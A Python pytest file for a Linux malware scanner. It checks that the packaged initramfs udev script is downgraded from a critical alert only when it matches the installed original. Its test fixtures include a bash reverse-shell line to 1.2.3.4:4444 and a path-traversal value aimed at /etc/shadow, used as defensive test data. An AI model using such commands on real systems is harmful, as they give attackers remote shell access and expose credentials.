"""
tests/test_system_initramfs_scripts.py
======================================
A cada kernel novo o ``mkinitramfs`` copia ``init-bottom/udev`` para
``/var/tmp/mkinitramfs_XXXXXX`` e o ``rm -rf /dev`` dele saía CRITICAL (5
falsos positivos na VPS entre 07 e 11/12). Com a quarentena ligada, a cópia
seria removida no meio da montagem da imagem de boot.

Só rebaixa quando o conteúdo é o do arquivo que o pacote instalou. Os casos de
ataque continuam CRITICAL. Os scripts são só TEXTO, nunca executados.
"""

from __future__ import annotations

import hashlib
import os
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock

import pytest

from ekprotection.config.manager import ConfigManager
from ekprotection.heuristics.engine import HeuristicEngine
from ekprotection.logs.models import LogLevel
from ekprotection.origin.system import SystemScripts
from ekprotection.scanner.engine import ScanEngine
from ekprotection.scanner.result import ScanVerdict

_UDEV = (b'#!/bin/sh -e\nudevadm control --exit\n'
         b'mount -n -o move /dev "${rootmnt:?}/dev"\nrm -rf /dev\n'
         b'ln -s "${rootmnt}/dev" /dev\n')
_EVIL = _UDEV + b"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n"
_REL = "init-bottom/udev"


def _write(path: Path, data: bytes, mode: int = 0o755) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
    path.chmod(mode)
    return path


@pytest.fixture
def env(tmp_path: Path, monkeypatch):
    root = tmp_path / "usr" / "scripts"
    info = tmp_path / "dpkg"
    build = tmp_path / "var" / "tmp"
    original = _write(root / _REL, _UDEV)
    listing = _write(
        info / "udev.md5sums",
        f"{hashlib.md5(_UDEV).hexdigest()}  {str(original).lstrip('/')}\n".encode(), 0o644)
    for d in (root, original.parent, info):
        d.chmod(0o755)

    monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path))
    cfg = ConfigManager(tmp_path / "config.yaml")
    cfg.load()
    cfg.set("scanner.repeat_suppress_seconds", 0)
    logs, quar = MagicMock(), MagicMock()
    system = SystemScripts(str(root), str(info), owner_uid=os.getuid(),
                           build_dirs=(str(build),))
    engine = ScanEngine(
        cfg, quar_manager=quar, log_manager=logs,
        heuristic_engine=HeuristicEngine(cfg, log_manager=logs),
        system_scripts=system,
    )
    return SimpleNamespace(
        root=root, info=info, build=build, original=original, listing=listing,
        logs=logs, quar=quar, engine=engine, system=system,
        copy=lambda data=_UDEV, rel=_REL, tree="mkinitramfs_Ab12Cd":
            _write(build / tree / "scripts" / rel, data),
    )


def _levels(env) -> list:
    return [c.kwargs.get("level") for c in env.logs.get_source.return_value.event.call_args_list]


def _assert_still_critical(env, path: Path) -> None:
    result = env.engine.scan_file(path)
    assert (result.verdict, result.risk_level) == (ScanVerdict.THREAT, "crítico")
    assert result.origin is None
    assert LogLevel.CRITICAL in _levels(env)
    env.quar.quarantine_file.assert_called_once()


@pytest.mark.parametrize("where", ["copy", "original"])
def test_intact_package_script_is_logged_but_not_critical(env, where):
    path = env.copy() if where == "copy" else env.original

    result = env.engine.scan_file(path)

    assert (result.verdict, result.risk_level) == (ScanVerdict.SUSPICIOUS, "médio")
    assert result.origin.startswith("sistema (")
    assert _levels(env) == [LogLevel.WARNING, LogLevel.WARNING]   # não cala
    env.quar.quarantine_file.assert_not_called()


def test_changed_copy_stays_critical(env):
    _assert_still_critical(env, env.copy(_EVIL))


def test_one_extra_byte_stays_critical(env):
    _assert_still_critical(env, env.copy(_UDEV + b"\n"))


def test_same_content_under_other_name_stays_critical(env):
    _assert_still_critical(env, env.copy(rel="init-bottom/outro"))


@pytest.mark.parametrize("tree", ["mkinitramfs_abc", "mkinitramfs_Ab12Cd7", "outra_pasta"])
def test_same_content_outside_build_tree_stays_critical(env, tree):
    _assert_still_critical(env, env.copy(tree=tree))


def test_tree_nested_below_build_dir_stays_critical(env):
    _assert_still_critical(env, env.copy(tree="x/mkinitramfs_Ab12Cd"))


def test_planted_script_without_package_stays_critical(env):
    env.original.write_bytes(_EVIL)           # quem tem root editou o original
    _assert_still_critical(env, env.copy(_EVIL))


def test_no_dpkg_listing_stays_critical(env):
    env.listing.unlink()
    _assert_still_critical(env, env.copy())


@pytest.mark.parametrize("target", ["original", "parent", "listing"])
def test_writable_by_others_stays_critical(env, target):
    {"original": env.original, "parent": env.original.parent,
     "listing": env.listing}[target].chmod(0o777)
    _assert_still_critical(env, env.copy())


def test_original_of_another_owner_stays_critical(env):
    env.engine._system = SystemScripts(str(env.root), str(env.info),
                                       owner_uid=os.getuid() + 1,
                                       build_dirs=(str(env.build),))
    _assert_still_critical(env, env.copy())


def test_symlinked_original_stays_critical(env, tmp_path):
    real = _write(tmp_path / "solto", _UDEV)
    env.original.unlink()
    env.original.symlink_to(real)
    _assert_still_critical(env, env.copy())


def test_content_swapped_between_hash_and_analysis_stays_critical(env, monkeypatch):
    """O hash vê o script legítimo, as regras leem outra coisa: não rebaixa."""
    path = env.copy()
    analyze = env.engine._heuristics.analyze

    def swap_then_analyze(p, **kw):
        path.write_bytes(_EVIL)
        return analyze(p, **kw)

    monkeypatch.setattr(env.engine._heuristics, "analyze", swap_then_analyze)
    _assert_still_critical(env, path)


def test_failure_in_the_check_keeps_the_alert(env, monkeypatch):
    monkeypatch.setattr(env.system, "label", MagicMock(side_effect=RuntimeError("x")))
    _assert_still_critical(env, env.copy())


def test_default_paths_are_the_system_ones(tmp_path):
    """Sem injeção: cópia forjada por usuário comum não é reconhecida."""
    forged = _write(tmp_path / "mkinitramfs_Ab12Cd" / "scripts" / _REL, _UDEV)
    assert SystemScripts().label(str(forged), hashlib.sha256(_UDEV).hexdigest()) is None
    assert SystemScripts().label(
        "/var/tmp/mkinitramfs_Ab12Cd/scripts/../../../etc/shadow", "0" * 64) is None
